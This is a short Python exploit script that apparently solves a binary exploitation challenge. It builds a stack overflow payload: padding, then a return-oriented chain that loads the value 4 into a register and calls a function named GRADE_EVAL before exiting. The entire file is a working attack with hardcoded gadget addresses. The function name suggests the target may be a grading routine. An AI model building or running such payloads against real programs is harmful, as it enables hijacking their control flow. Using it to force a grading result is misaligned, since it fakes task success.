import struct
import sys


def p64(value):
    return struct.pack("<Q", value)


RET = 0x401A34         
POP_RDI = 0x401A33  
GRADE_EVAL = 0x401978
EXIT_PLT = 0x4016E0  

payload = b"A" * 0x18         
payload += p64(RET)         
payload += p64(POP_RDI)      
payload += p64(4)       
payload += p64(GRADE_EVAL)   
payload += p64(EXIT_PLT)
payload += b"\n"

sys.stdout.buffer.write(payload)
